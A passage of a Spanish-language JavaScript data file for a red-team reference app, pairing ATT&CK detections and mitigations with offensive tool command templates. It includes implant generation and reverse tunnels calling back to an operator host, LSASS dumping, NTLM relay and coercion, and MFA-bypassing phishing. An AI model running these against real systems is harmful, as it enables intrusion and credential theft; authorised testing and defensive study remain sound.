/* ==========================================================================
   RED TEAM FIELD MANUAL — Technical Reference Datasets
   MITRE ATT&CK, Tool Arsenal, Ports, Hashcat, Event IDs, OPSEC, Checklists
   ========================================================================== */

window.RT_DATA = {
  // ATT&CK Enterprise v20.1. Cada ficha ilustra una técnica y sus referencias
  // defensivas. Las medidas en español son recomendaciones editoriales.
  mitreTactics: [
    {
      id: "TA0043", name: "Reconnaissance", es: "Reconocimiento",
      technique: "T1594 · Consulta de sitios web de la organización",
      strategy: "DET0810", controls: ["M1056"],
      sources: "Registros web, CDN y avisos del personal",
      detection: [
        "Revisa aumentos inusuales de consultas a directorios de personal y documentos públicos. Compara el patrón con el de los buscadores legítimos.",
        "Contrasta avisos de contactos sospechosos con la información publicada. La consulta de fuentes externas puede no dejar rastro interno."
      ],
      mitigation: [
        "Revisa los datos personales y metadatos antes de publicar documentos. Asigna un responsable a cada directorio público.",
        "Retira información obsoleta y exige autenticación para documentos internos. El contenido público seguirá siendo consultable."
      ]
    },
    {
      id: "TA0042", name: "Resource Development", es: "Desarrollo de recursos",
      technique: "T1583 · Adquisición de infraestructura",
      strategy: "DET0895", controls: ["M1056"],
      sources: "Avisos de protección de marca, correo y DNS corporativo",
      detection: [
        "Contrasta los avisos sobre dominios parecidos a la marca con el inventario de dominios y proveedores autorizados.",
        "Comprueba si hay mensajes recibidos o consultas DNS hacia esos dominios. La similitud del nombre por sí sola no acredita un abuso."
      ],
      mitigation: [
        "Mantén un proceso de verificación y denuncia de suplantaciones ante el proveedor correspondiente.",
        "Bloquea los destinos confirmados como fraudulentos en los controles de correo y navegación. Esta medida limita la exposición interna a recursos que gestiona un tercero."
      ]
    },
    {
      id: "TA0001", name: "Initial Access", es: "Acceso inicial",
      technique: "T1133 · Servicios de acceso remoto externo",
      strategy: "DET0354", controls: ["M1032", "M1035"],
      sources: "Proveedor de identidad, VPN e inventario de dispositivos",
      detection: [
        "Correlaciona accesos remotos satisfactorios desde dispositivos desconocidos con el historial de la cuenta y el estado de gestión del equipo.",
        "Revisa los accesos seguidos de actividad ajena al puesto. Contrasta los cambios de ubicación con viajes, redes corporativas y turnos."
      ],
      mitigation: [
        "Exige autenticación multifactor resistente al phishing para el acceso remoto y revisa las excepciones.",
        "Restringe los servicios remotos a usuarios y equipos autorizados. Retira permisos al terminar contratos o cambiar funciones."
      ]
    },
    {
      id: "TA0002", name: "Execution", es: "Ejecución",
      technique: "T1204 · Ejecución iniciada por el usuario",
      strategy: "DET0478", controls: ["M1038", "M1040"],
      sources: "Pasarela de correo, descargas y registros de procesos del equipo",
      detection: [
        "Relaciona la apertura de un archivo recibido con procesos inesperados iniciados por el lector de documentos o el navegador.",
        "Comprueba la firma, el origen y la frecuencia del programa en equipos similares. Revisa si corresponde a una actualización aprobada."
      ],
      mitigation: [
        "Aplica políticas de ejecución que solo permitan aplicaciones aprobadas en equipos sensibles.",
        "Activa la protección de comportamiento del equipo y limita la creación de procesos desde aplicaciones ofimáticas cuando el trabajo lo permita."
      ]
    },
    {
      id: "TA0003", name: "Persistence", es: "Persistencia",
      technique: "T1053 · Tareas programadas",
      strategy: "DET0094", controls: ["M1047", "M1026"],
      sources: "Historial del programador de tareas, inventario de software y registro de cambios",
      detection: [
        "Compara tareas nuevas o modificadas con el inventario aprobado. Revisa el propietario, el programa asociado y la cuenta de ejecución.",
        "Relaciona la primera ejecución con el alta de la tarea y comprueba si coincide con un despliegue autorizado."
      ],
      mitigation: [
        "Limita la administración de tareas privilegiadas y utiliza cuentas de servicio con los permisos mínimos necesarios.",
        "Audita periódicamente tareas y propietarios. Retira las que ya no tengan una función justificada tras comprobar sus dependencias."
      ]
    },
    {
      id: "TA0004", name: "Privilege Escalation", es: "Elevación de privilegios",
      technique: "T1548 · Abuso de mecanismos de elevación",
      strategy: "DET0345", controls: ["M1026", "M1028"],
      sources: "Auditoría de privilegios, registros del sistema y autorizaciones administrativas",
      detection: [
        "Revisa discrepancias entre la identidad que inicia una aplicación y el nivel de privilegios que obtiene.",
        "Cruza las elevaciones inusuales con las solicitudes de administración temporal, las ventanas de mantenimiento y los cambios de política."
      ],
      mitigation: [
        "Separa las cuentas administrativas de las de uso diario y concede privilegios con caducidad.",
        "Centraliza la configuración de los mecanismos de elevación del sistema operativo y controla quién puede modificarla."
      ]
    },
    {
      id: "TA0005", name: "Stealth", es: "Ocultación",
      technique: "T1036 · Suplantación de la apariencia de un recurso legítimo",
      strategy: "DET0127", controls: ["M1045", "M1022"],
      sources: "Inventario de aplicaciones, firmas digitales y registros de ejecución",
      detection: [
        "Compara nombre, editor, firma y ubicación de los programas con el catálogo de software aprobado.",
        "Investiga las discrepancias con el equipo de despliegue. Valora si otros equipos con la misma versión presentan los mismos metadatos."
      ],
      mitigation: [
        "Exige firmas de editores de confianza para el software gestionado y revisa las excepciones.",
        "Restringe la escritura en directorios de aplicaciones y protege los paquetes de distribución frente a cambios no autorizados."
      ]
    },
    {
      id: "TA0112", name: "Defense Impairment", es: "Deterioro de las defensas",
      technique: "T1685 · Desactivación o modificación de herramientas de seguridad",
      strategy: "DET0497", controls: ["M1054", "M1018"],
      sources: "Consola de seguridad, registros de cambios y supervisión independiente de sensores",
      detection: [
        "Alerta si una herramienta de protección deja de informar mientras el equipo sigue activo en el inventario de red.",
        "Contrasta cambios en las políticas de protección con las aprobaciones registradas. Descarta fallos generales de conectividad o mantenimiento."
      ],
      mitigation: [
        "Activa la protección contra manipulaciones y administra la configuración desde una consola restringida.",
        "Separa los permisos de administración de seguridad de los de uso cotidiano. Conserva los avisos en un sistema independiente."
      ]
    },
    {
      id: "TA0006", name: "Credential Access", es: "Acceso a credenciales",
      technique: "T1003 · Obtención de credenciales del sistema operativo",
      strategy: "DET0234", controls: ["M1043", "M1026"],
      sources: "Alertas de protección de credenciales y auditoría de procesos privilegiados",
      detection: [
        "Investiga avisos de acceso anómalo a recursos protegidos de autenticación. Identifica el proceso, el editor y la cuenta implicada.",
        "Contrasta el acceso con diagnósticos autorizados y revisa la actividad posterior de las identidades potencialmente afectadas."
      ],
      mitigation: [
        "Habilita el aislamiento de credenciales que admita el sistema operativo y controla su estado desde la consola de gestión.",
        "Reduce el número de administradores locales y separa las identidades privilegiadas por entorno."
      ]
    },
    {
      id: "TA0007", name: "Discovery", es: "Descubrimiento",
      technique: "T1069 · Consulta de grupos y permisos",
      strategy: "DET0179", controls: [],
      sources: "Auditoría del directorio, consultas de identidad y actividad de aplicaciones",
      detection: [
        "Revisa consultas de pertenencia a grupos que se aparten del volumen y alcance habituales de la cuenta.",
        "Distingue las sincronizaciones del directorio y las revisiones de permisos aprobadas de la actividad de aplicaciones sin esa función."
      ],
      mitigation: [
        "Las consultas de grupos son una función legítima del directorio. Revisa los permisos adicionales que permiten leer información sensible.",
        "Limita el alcance de las integraciones de identidad y retira autorizaciones obsoletas sin interrumpir las consultas necesarias."
      ]
    },
    {
      id: "TA0008", name: "Lateral Movement", es: "Movimiento lateral",
      technique: "T1021.001 · Escritorio remoto (RDP)",
      strategy: "DET0327", controls: ["M1030", "M1035"],
      sources: "Sesiones de escritorio remoto, registros de autenticación y flujos entre segmentos",
      detection: [
        "Revisa conexiones internas de escritorio remoto entre equipos sin relación de administración conocida.",
        "Relaciona la sesión con la actividad posterior en el destino y comprueba si el origen y la cuenta corresponden al equipo de soporte asignado."
      ],
      mitigation: [
        "Separa redes de usuarios y administración. Permite conexiones de gestión únicamente desde orígenes autorizados.",
        "Limita el acceso remoto a quienes lo necesiten y revisa los permisos tras cambios de puesto o finalización de tareas."
      ]
    },
    {
      id: "TA0009", name: "Collection", es: "Recopilación",
      technique: "T1213 · Datos de repositorios de información",
      strategy: "DET0413", controls: ["M1018", "M1047"],
      sources: "Auditoría de repositorios, bibliotecas documentales y aplicaciones conectadas",
      detection: [
        "Identifica lecturas o descargas de muchas colecciones sensibles por una identidad que normalmente solo utiliza una de ellas.",
        "Compara la actividad con migraciones, copias de seguridad y exportaciones autorizadas. Comprueba qué información llegó a consultarse."
      ],
      mitigation: [
        "Asigna acceso por función y revisa periódicamente miembros, enlaces compartidos y permisos heredados.",
        "Audita las exportaciones de información sensible y solicita a los responsables de los datos que revisen las excepciones."
      ]
    },
    {
      id: "TA0011", name: "Command and Control", es: "Mando y control",
      technique: "T1071 · Protocolos de la capa de aplicación",
      strategy: "DET0444", controls: ["M1037", "M1031"],
      sources: "Pasarela web, DNS corporativo y conexiones atribuidas a procesos",
      detection: [
        "Examina comunicaciones repetidas con destinos infrecuentes y comprueba si la aplicación de origen necesita acceso a Internet.",
        "Contrasta el destino con los servicios contratados y la actividad de equipos equivalentes. Descarta actualizaciones y sincronizaciones legítimas."
      ],
      mitigation: [
        "Aplica políticas de salida por función del equipo y canaliza el tráfico web por pasarelas gestionadas.",
        "Utiliza controles de prevención de intrusiones para destinos maliciosos confirmados. Revisa los bloqueos y sus excepciones."
      ]
    },
    {
      id: "TA0010", name: "Exfiltration", es: "Exfiltración",
      technique: "T1567 · Transferencia de datos a través de servicios web",
      strategy: "DET0548", controls: ["M1057", "M1021"],
      sources: "Prevención de pérdida de datos (DLP), auditoría de nube y pasarela web",
      detection: [
        "Relaciona la lectura de documentos clasificados con cargas a destinos externos ajenos a los espacios corporativos aprobados.",
        "Comprueba la identidad, el destinatario, la sensibilidad y el resultado de la transferencia. Distingue intentos bloqueados de envíos completados."
      ],
      mitigation: [
        "Aplica controles de prevención de pérdida de datos según la clasificación y el destinatario autorizado.",
        "Restringe las cargas a servicios web no aprobados y habilita un canal corporativo para compartir información con terceros."
      ]
    },
    {
      id: "TA0040", name: "Impact", es: "Impacto",
      technique: "T1486 · Cifrado de datos con impacto en la disponibilidad",
      strategy: "DET0215", controls: ["M1040", "M1053"],
      sources: "Monitorización de archivos, estado de servicios y consola de copias de seguridad",
      detection: [
        "Correlaciona cambios masivos de archivos con errores de lectura, pérdida de disponibilidad y avisos de protección del equipo.",
        "Contrasta el intervalo con trabajos de mantenimiento y confirma con negocio qué funciones se han interrumpido."
      ],
      mitigation: [
        "Habilita la protección de comportamiento frente a cambios destructivos en archivos críticos.",
        "Mantén copias aisladas y comprueba la restauración, la integridad de los datos y el cumplimiento de los objetivos RTO y RPO."
      ]
    }
  ],

  /* ------------------------------------------------------------------------
     ARSENAL DE HERRAMIENTAS
     ------------------------------------------------------------------------ */
  tools: [
    {
      name: "NetExec (nxc)",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Medio-Bajo",
      desc: "Sucesor moderno de CrackMapExec. Suite integral para enumeración y auditoría sobre SMB, LDAP, WinRM, WMI, MSSQL, RDP y SSH.",
      cmd: "nxc smb {{TARGET_IP}}/24 -u '{{USER}}' -p '{{PASS}}' --shares"
    },
    {
      name: "BloodHound CE / SharpHound",
      category: "Active Directory",
      platform: "Cross-Platform / C#",
      noise: "Medio-Alto",
      desc: "Mapeo basado en grafos de relaciones, ACLs, sesiones y rutas de ataque en Active Directory y Entra ID. OPSEC: fracciona métodos de recolección si hay MDI.",
      cmd: "bloodhound-python -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -dc {{DC_IP}} -c All"
    },
    {
      name: "Certipy",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Bajo-Medio",
      desc: "Herramienta estándar para auditar y explotar AD CS (ESC1–ESC16): enrolamiento, PKINIT, Shadow Credentials, relay y Certifried (CVE-2022-26923).",
      cmd: "certipy find -u '{{USER}}@{{DOMAIN}}' -p '{{PASS}}' -dc-ip {{DC_IP}} -vulnerable -stdout"
    },
    {
      name: "Impacket Suite",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Variable",
      desc: "Colección de scripts Python para interactuar con protocolos Windows a bajo nivel (SMB, MSRPC, Kerberos, LDAP, TDS).",
      cmd: "impacket-GetUserSPNs {{DOMAIN}}/{{USER}}:'{{PASS}}' -dc-ip {{DC_IP}} -request"
    },
    {
      name: "bloodyAD",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Bajo",
      desc: "Manipulación de objetos AD vía LDAP/LDAPS sin tocar herramientas de MS: set de ACLs, Shadow Credentials, RBCD, contraseñas y UAC. Soporta autenticación Kerberos/cert.",
      cmd: "bloodyAD -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} --host {{DC_IP}} get writable"
    },
    {
      name: "Rubeus",
      category: "Active Directory",
      platform: "Windows / C#",
      noise: "Medio",
      desc: "Toolkit en C# para interacción directa con Kerberos en Windows: Kerberoasting selectivo, AS-REP, S4U, PKINIT, tgtdeleg y Diamond/Sapphire tickets.",
      cmd: "Rubeus.exe kerberoast /user:svc_sql /format:hashcat /nowrap"
    },
    {
      name: "Kerbrute",
      category: "Active Directory",
      platform: "Go / Cross-Platform",
      noise: "Bajo (sin 4625)",
      desc: "Enumeración rápida de usuarios y validación de credenciales mediante paquetes Kerberos Pre-Auth (AS-REQ) sin generar tráfico SMB ni Event ID 4625.",
      cmd: "kerbrute userenum -d {{DOMAIN}} --dc {{DC_IP}} users.txt"
    },
    {
      name: "Coercer",
      category: "Active Directory",
      platform: "Linux / Python",
      noise: "Medio-Alto",
      desc: "Automatiza la coerción de autenticación (PetitPotam/MS-EFSR, PrinterBug/MS-RPRN, DFSCoerce/MS-DFSNM, ShadowCoerce) para forzar NTLM de cuentas de máquina.",
      cmd: "coercer coerce -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -t {{DC_IP}} -l {{LHOST}}"
    },
    {
      name: "Certify / PKINITtools",
      category: "Active Directory",
      platform: "C# / Python",
      noise: "Bajo-Medio",
      desc: "Equivalentes Windows/Linux a Certipy para flujo de certificados: gettgtpkinit, getnthash (UnPAC-the-hash) y Pass-the-Cert.",
      cmd: "python3 gettgtpkinit.py -cert-pfx admin.pfx {{DOMAIN}}/administrator admin.ccache"
    },
    {
      name: "Whisker / pyWhisker",
      category: "Active Directory",
      platform: "C# / Python",
      noise: "Bajo",
      desc: "Abusa de msDS-KeyCredentialLink (Shadow Credentials) para añadir claves y autenticar vía PKINIT cuando se tiene GenericWrite/GenericAll sobre un objeto.",
      cmd: "pywhisker -d {{DOMAIN}} -u '{{USER}}' -p '{{PASS}}' --target 'victim$' --action add"
    },
    {
      name: "gMSADumper / GoldenGMSA",
      category: "Active Directory",
      platform: "Python / C#",
      noise: "Bajo",
      desc: "Lee contraseñas de cuentas gMSA (msDS-ManagedPassword) con permisos adecuados, o calcula la clave offline desde el KDS Root Key (Golden gMSA).",
      cmd: "python3 gMSADumper.py -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}}"
    },
    {
      name: "pyLAPS / LAPSDumper",
      category: "Active Directory",
      platform: "Python",
      noise: "Bajo",
      desc: "Lee contraseñas LAPS (ms-Mcs-AdmPwd / msLAPS-Password) de objetos de equipo sobre los que se tiene el derecho de lectura delegado.",
      cmd: "nxc ldap {{DC_IP}} -u '{{USER}}' -p '{{PASS}}' -M laps"
    },
    {
      name: "SharpSCCM / sccmhunter",
      category: "Active Directory",
      platform: "C# / Python",
      noise: "Medio",
      desc: "Auditoría de Microsoft Configuration Manager (SCCM/MECM): credenciales NAA, relay de cuentas de máquina del MP, CMPivot y takeover del site (ELEVATE).",
      cmd: "python3 sccmhunter.py find -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -dc-ip {{DC_IP}}"
    },
    {
      name: "Evil-WinRM",
      category: "Lateral Movement",
      platform: "Linux / Ruby",
      noise: "Medio",
      desc: "Cliente interactivo de WinRM orientado a post-explotación con soporte para Pass-the-Hash, Kerberos, carga de scripts y transferencias.",
      cmd: "evil-winrm -i {{TARGET_IP}} -u '{{USER}}' -H '{{HASH}}'"
    },
    {
      name: "Responder",
      category: "Credential Access",
      platform: "Linux / Python",
      noise: "Alto",
      desc: "Auditoría de protocolos de resolución de nombres multicast/broadcast (LLMNR, NBT-NS, mDNS). Úsalo en modo análisis (-A) primero para no envenenar en producción sin aviso.",
      cmd: "sudo responder -I eth0 -wv"
    },
    {
      name: "mitm6",
      category: "Credential Access",
      platform: "Linux / Python",
      noise: "Alto",
      desc: "Evalúa la exposición de redes IPv4 que mantienen DHCPv6/SLAAC activo sin protección RA Guard o DNS dinámico seguro. Combínalo con ntlmrelayx.",
      cmd: "sudo mitm6 -d {{DOMAIN}}"
    },
    {
      name: "krbrelayx / ntlmrelayx",
      category: "Credential Access",
      platform: "Linux / Python",
      noise: "Medio",
      desc: "Núcleo del relay NTLM/Kerberos: relay a LDAP (RBCD/Shadow Creds), a AD CS (ESC8/ESC11), a SMB y unPAC. Combínalo con coerción para tomar cuentas de máquina.",
      cmd: "impacket-ntlmrelayx -t ldap://{{DC_IP}} --delegate-access --no-dump"
    },
    {
      name: "Ligolo-ng",
      category: "Pivoting & C2",
      platform: "Go / Cross-Platform",
      noise: "Bajo",
      desc: "Tunneling Capa 3 mediante interfaz TUN virtual. Permite enrutar paquetes nativos (nmap -sS, ping) sin proxychains.",
      cmd: "./agent -connect {{LHOST}}:11601 -ignore-cert"
    },
    {
      name: "Chisel",
      category: "Pivoting & C2",
      platform: "Go / Cross-Platform",
      noise: "Bajo-Medio",
      desc: "Túnel TCP/UDP sobre HTTP. Ideal para proxies SOCKS5 reversos y port forwarding en entornos restringidos.",
      cmd: "chisel server -p 8000 --reverse  # Cliente: chisel client {{LHOST}}:8000 R:socks"
    },
    {
      name: "Sliver C2",
      category: "Pivoting & C2",
      platform: "Go / Cross-Platform",
      noise: "Configurable",
      desc: "Framework C2 open-source multi-operador (Bishop Fox) con soporte mTLS, HTTP(S), DNS, WireGuard y gestor de extensiones Armory (BOFs).",
      cmd: "generate --mtls {{LHOST}} --os windows --arch amd64 --save ./implant.exe"
    },
    {
      name: "Havoc C2",
      category: "Pivoting & C2",
      platform: "C / C++ / Go",
      noise: "Configurable",
      desc: "Framework C2 moderno con agente Demon, soporte nativo para BOFs, indirect syscalls y sleep obfuscation (Ekko).",
      cmd: "teamserver server --profile profiles/havoc.yaotl"
    },
    {
      name: "Mythic C2",
      category: "Pivoting & C2",
      platform: "Docker / Polyglot",
      noise: "Configurable",
      desc: "Plataforma C2 modular en microservicios con agentes multiplataforma (Apollo, Poseidon, Medusa) y trazabilidad completa para reporting.",
      cmd: "sudo ./mythic-cli start"
    },
    {
      name: "Subfinder",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Pasivo",
      desc: "Enumeración pasiva de subdominios agregando fuentes OSINT y APIs (crt.sh, Shodan, Censys, VirusTotal, SecurityTrails).",
      cmd: "subfinder -d {{DOMAIN}} -all -recursive -o subs.txt"
    },
    {
      name: "Naabu",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Medio-Alto",
      desc: "Escáner rápido de puertos SYN/CONNECT escrito en Go, integrable en pipelines con Subfinder y Httpx.",
      cmd: "naabu -list subs.txt -top-ports 100 -o live_ports.txt"
    },
    {
      name: "Httpx",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Bajo-Medio",
      desc: "Sonda HTTP rápida que detecta servicios web activos, títulos, códigos de estado, tecnologías, TLS y CDN.",
      cmd: "cat subs.txt | httpx -title -tech-detect -status-code -o web_assets.txt"
    },
    {
      name: "Nuclei",
      category: "Web & AppSec",
      platform: "Go / Cross-Platform",
      noise: "Medio-Alto",
      desc: "Escáner basado en plantillas YAML para detectar CVEs, exposiciones, paneles por defecto y malas configuraciones con alta precisión.",
      cmd: "nuclei -l web_assets.txt -severity high,critical -o findings.txt"
    },
    {
      name: "FFUF",
      category: "Web & AppSec",
      platform: "Go / Cross-Platform",
      noise: "Alto",
      desc: "Fuzzer web de alto rendimiento para descubrimiento de rutas, parámetros, vhosts y endpoints de APIs.",
      cmd: "ffuf -u https://{{DOMAIN}}/FUZZ -w wordlist.txt -mc 200,301,302,403"
    },
    {
      name: "Nmap",
      category: "Recon & OSINT",
      platform: "Cross-Platform",
      noise: "Configurable",
      desc: "Estándar de descubrimiento de red, fingerprinting de servicios/SO y scripts NSE de auditoría.",
      cmd: "nmap -sS -sV -Pn -T3 --top-ports 1000 {{TARGET_IP}} -oA scan"
    },
    {
      name: "Gitleaks / TruffleHog",
      category: "Recon & OSINT",
      platform: "Go / Cross-Platform",
      noise: "Pasivo",
      desc: "Auditoría de historial Git, repositorios y sistemas de archivos para localizar claves API, tokens y credenciales hardcodeadas.",
      cmd: "trufflehog git https://github.com/org/repo --only-verified"
    },
    {
      name: "Evilginx2",
      category: "Initial Access",
      platform: "Go / Cross-Platform",
      noise: "Externo (Phishing)",
      desc: "Proxy inverso para phishing Adversary-in-the-Middle (AiTM): captura credenciales y cookies de sesión evadiendo MFA basado en apps/SMS. Solo con dominio y RoE aprobados.",
      cmd: "evilginx2 -p ./phishlets  # config + phishlet + lure"
    },
    {
      name: "GoPhish",
      category: "Initial Access",
      platform: "Go / Web",
      noise: "Externo (Phishing)",
      desc: "Framework de gestión de campañas de phishing autorizadas: plantillas, landing pages, seguimiento de aperturas/clics y reporting para la fase de Social Engineering.",
      cmd: "./gophish  # admin en https://127.0.0.1:3333"
    },
    {
      name: "GraphRunner / TokenTactics",
      category: "Cloud & Entra ID",
      platform: "PowerShell",
      noise: "Variable",
      desc: "Post-explotación en Microsoft 365 / Entra ID: abuso de tokens OAuth/refresh, device code phishing, pillage de correo, Teams y SharePoint, y persistencia por App.",
      cmd: "Invoke-RefreshToMSGraphToken -domain {{DOMAIN}} -refreshToken $rt"
    },
    {
      name: "LinPEAS / WinPEAS",
      category: "PrivEsc & Audit",
      platform: "Linux / Windows",
      noise: "Medio-Alto",
      desc: "Scripts exhaustivos de auditoría local para enumerar vectores de escalada, permisos débiles y secretos locales. Ruidosos en disco: valora PrivescCheck/Seatbelt para OPSEC fina.",
      cmd: "./linpeas.sh -a > /tmp/audit.txt"
    },
    {
      name: "Seatbelt / PrivescCheck",
      category: "PrivEsc & Audit",
      platform: "C# / PowerShell",
      noise: "Bajo-Medio",
      desc: "Enumeración de host Windows orientada a OPSEC (ejecutable en memoria): recopila información de seguridad, credenciales y rutas de privesc con menor huella que WinPEAS.",
      cmd: "Seatbelt.exe -group=all -q"
    },
    {
      name: "Snaffler",
      category: "Discovery",
      platform: "C# / Windows",
      noise: "Medio",
      desc: "Rastrea shares SMB del dominio buscando ficheros y secretos interesantes (contraseñas, claves, configs) con reglas de clasificación. Útil para localizar Crown Jewels.",
      cmd: "Snaffler.exe -s -o snaffler.log -d {{DOMAIN}}"
    },
    {
      name: "pspy64",
      category: "PrivEsc & Audit",
      platform: "Linux / Go",
      noise: "Bajo",
      desc: "Monitoriza procesos y eventos del sistema de archivos en tiempo real sin root (observa cron jobs ocultos y comandos con credenciales).",
      cmd: "./pspy64 -pf -i 1000"
    },
    {
      name: "ROADtools (roadrecon)",
      category: "Cloud & Entra ID",
      platform: "Python / Cross-Platform",
      noise: "Bajo",
      desc: "Framework de auditoría para Microsoft Entra ID (Azure AD). Extrae el grafo de identidades a SQLite y ofrece UI web de análisis.",
      cmd: "roadrecon auth && roadrecon gather && roadrecon ui"
    },
    {
      name: "AADInternals",
      category: "Cloud & Entra ID",
      platform: "PowerShell",
      noise: "Variable",
      desc: "Módulo PowerShell para reconocimiento, análisis de federación, tokens, PRT y configuraciones de Microsoft Entra ID / M365.",
      cmd: "Get-AADIntTenantDetails -DomainName '{{DOMAIN}}'"
    },
    {
      name: "Pacu",
      category: "Cloud & Entra ID",
      platform: "Python / AWS",
      noise: "Variable",
      desc: "Framework modular de auditoría ofensiva para AWS (IAM privesc, S3, Lambda, EC2, STS).",
      cmd: "python3 pacu.py  # Dentro: run iam__privesc_scan"
    },
    {
      name: "ScoutSuite / Prowler",
      category: "Cloud & Entra ID",
      platform: "Python / Multi-Cloud",
      noise: "Bajo (Read-Only)",
      desc: "Auditoría automatizada de postura de seguridad multi-cloud (AWS, Azure, GCP, M365) frente a benchmarks CIS.",
      cmd: "prowler aws --severity critical high"
    },
    {
      name: "Peirates / kube-hunter",
      category: "Cloud & Entra ID",
      platform: "Go / Python / K8s",
      noise: "Medio",
      desc: "Auditoría post-explotación en clústeres Kubernetes: ServiceAccounts, RBAC, acceso a metadatos cloud y escape de pods.",
      cmd: "./peirates -s https://kubernetes.default.svc:443"
    },
    {
      name: "Atomic Red Team",
      category: "Purple Team",
      platform: "Cross-Platform",
      noise: "Controlado",
      desc: "Biblioteca abierta de pruebas atómicas reproducibles mapeadas a técnicas MITRE ATT&CK para validar detecciones SIEM/EDR.",
      cmd: "Invoke-AtomicTest T1003.001 -CheckPrereqs"
    },
    {
      name: "MITRE Caldera",
      category: "Purple Team",
      platform: "Python / Web",
      noise: "Controlado",
      desc: "Plataforma de emulación autónoma de adversarios de MITRE basada en perfiles de grupos APT y ATT&CK.",
      cmd: "python3 server.py --insecure"
    },
    {
      name: "VECTR",
      category: "Purple Team",
      platform: "Docker / Web",
      noise: "N/A (Reporting)",
      desc: "Plataforma de registro y seguimiento de ejercicios Purple Team: correlaciona TTPs ejecutados con detecciones, cobertura ATT&CK y métricas MTTD/MTTC.",
      cmd: "docker compose up -d  # UI en https://localhost:8081"
    },
    {
      name: "Hashcat",
      category: "Credential Access",
      platform: "Cross-Platform / GPU",
      noise: "Offline (Cero)",
      desc: "Motor de auditoría de fortaleza de contraseñas offline acelerado por GPU. Ruido CERO sobre el objetivo: externaliza aquí todo el cracking.",
      cmd: "hashcat -m 13100 hashes.txt rockyou.txt -r rules/best64.rule"
    },
    {
      name: "DonPAPI",
      category: "Credential Access",
      platform: "Python / Linux",
      noise: "Medio",
      desc: "Auditoría remota de secretos DPAPI (navegadores, Credential Manager, Wi-Fi, claves maestras) sin abrir handle a LSASS.",
      cmd: "donpapi collect -u '{{USER}}' -p '{{PASS}}' -d {{DOMAIN}} -t {{TARGET_IP}}"
    },
    {
      name: "nanodump / SharpDPAPI",
      category: "Credential Access",
      platform: "BOF / C#",
      noise: "Bajo-Medio",
      desc: "Volcado de LSASS con menor huella (minidump en memoria, sin MiniDumpWriteDump clásico) y tratamiento offline de secretos DPAPI de dominio.",
      cmd: "nanodump --fork -w lsass.dmp   # BOF dentro del C2"
    }
  ],

  /* ------------------------------------------------------------------------
     PUERTOS CRÍTICOS
     ------------------------------------------------------------------------ */
  ports: [
    { port: "21 / TCP", service: "FTP", focus: "Acceso anónimo, versiones obsoletas, ficheros de configuración sensibles y transferencia en claro." },
    { port: "22 / TCP", service: "SSH", focus: "Métodos de auth (Password vs Key), túneles (-D/-L/-R), versiones OpenSSH, agent forwarding." },
    { port: "23 / TCP", service: "Telnet", focus: "Credenciales en claro, dispositivos de red/IoT legacy, banners con versión." },
    { port: "25 / 587", service: "SMTP", focus: "User enum (VRFY/EXPN/RCPT), Open Relay, validación de SPF/DKIM/DMARC para campañas autorizadas." },
    { port: "53 / TCP-UDP", service: "DNS", focus: "Zone Transfer (AXFR), registros SRV (_ldap._tcp, _kerberos._tcp), DNS tunneling/exfil." },
    { port: "80 / 443 / 8080", service: "HTTP(S)", focus: "VHosts, APIs (REST/GraphQL/Swagger), SSRF, IDOR, paneles admin, cabeceras, TLS/Certificados." },
    { port: "88 / TCP-UDP", service: "Kerberos", focus: "Enumeración de usuarios (Kerbrute), AS-REP Roasting, Kerberoasting, PKINIT (AD CS)." },
    { port: "111 / TCP-UDP", service: "RPCbind / Portmapper", focus: "Enumeración de servicios RPC (NFS, NIS), mapeo de puertos dinámicos en UNIX." },
    { port: "135 / TCP", service: "MSRPC", focus: "Endpoint Mapper, DCOM/WMI lateral, interfaces RPC de coerción (MS-EFSR/PetitPotam, MS-RPRN/PrinterBug, MS-DFSNM)." },
    { port: "139 / 445", service: "SMB", focus: "Null sessions, firma SMB (Signing off → Relay), SYSVOL/NETLOGON, shares escribibles, secretsdump." },
    { port: "161 / UDP", service: "SNMP", focus: "Community strings por defecto (public/private), enumeración de interfaces, procesos, usuarios y rutas (snmpwalk)." },
    { port: "389 / 636 / 3268", service: "LDAP / LDAPS / GC", focus: "Enumeración de AD (BloodHound, ACLs, LAPS, GPOs, Delegación), Channel Binding / LDAP Signing." },
    { port: "623 / UDP", service: "IPMI / BMC", focus: "Volcado de hashes IPMI 2.0 (RAKP), credenciales por defecto de iDRAC/iLO, acceso out-of-band al servidor." },
    { port: "1433 / TCP", service: "MSSQL", focus: "Auth mixta, SQL Links entre servidores, xp_cmdshell, UNC path coercion, rol de SCCM." },
    { port: "1521 / TCP", service: "Oracle TNS", focus: "Enumeración de SID, cuentas por defecto, TNS poisoning, lectura/escritura de ficheros." },
    { port: "2049 / TCP", service: "NFS", focus: "Exports montables (showmount -e), flag no_root_squash, secretos en volúmenes compartidos." },
    { port: "2375 / 2376", service: "Docker API", focus: "Socket/daemon Docker expuesto sin TLS: creación de contenedores privilegiados = escape a host trivial." },
    { port: "3306 / 5432", service: "MySQL / PostgreSQL", focus: "Credenciales por defecto, lectura de archivos, COPY FROM PROGRAM (Postgres), pivoteo a datos." },
    { port: "3389 / TCP", service: "RDP", focus: "NLA status, Restricted Admin Mode (PtH via xfreerdp), Session Hijacking, BlueKeep en legacy." },
    { port: "5985 / 5986", service: "WinRM", focus: "PowerShell Remoting, acceso interactivo con evil-winrm usando credenciales o NT hashes." },
    { port: "5900 / TCP", service: "VNC", focus: "Autenticación débil o nula, control gráfico remoto, contraseñas cortas (8 chars) auditables." },
    { port: "6379 / TCP", service: "Redis", focus: "Acceso sin autenticación, RCE vía module load / cron write, lectura de tokens de sesión en memoria." },
    { port: "6443 / 10250", service: "Kubernetes API / Kubelet", focus: "Acceso anónimo o con tokens robados, enumeración RBAC, ejecución en pods." },
    { port: "9200 / 9300", service: "Elasticsearch", focus: "Índices sin autenticación, exposición masiva de datos/logs, versiones con RCE." },
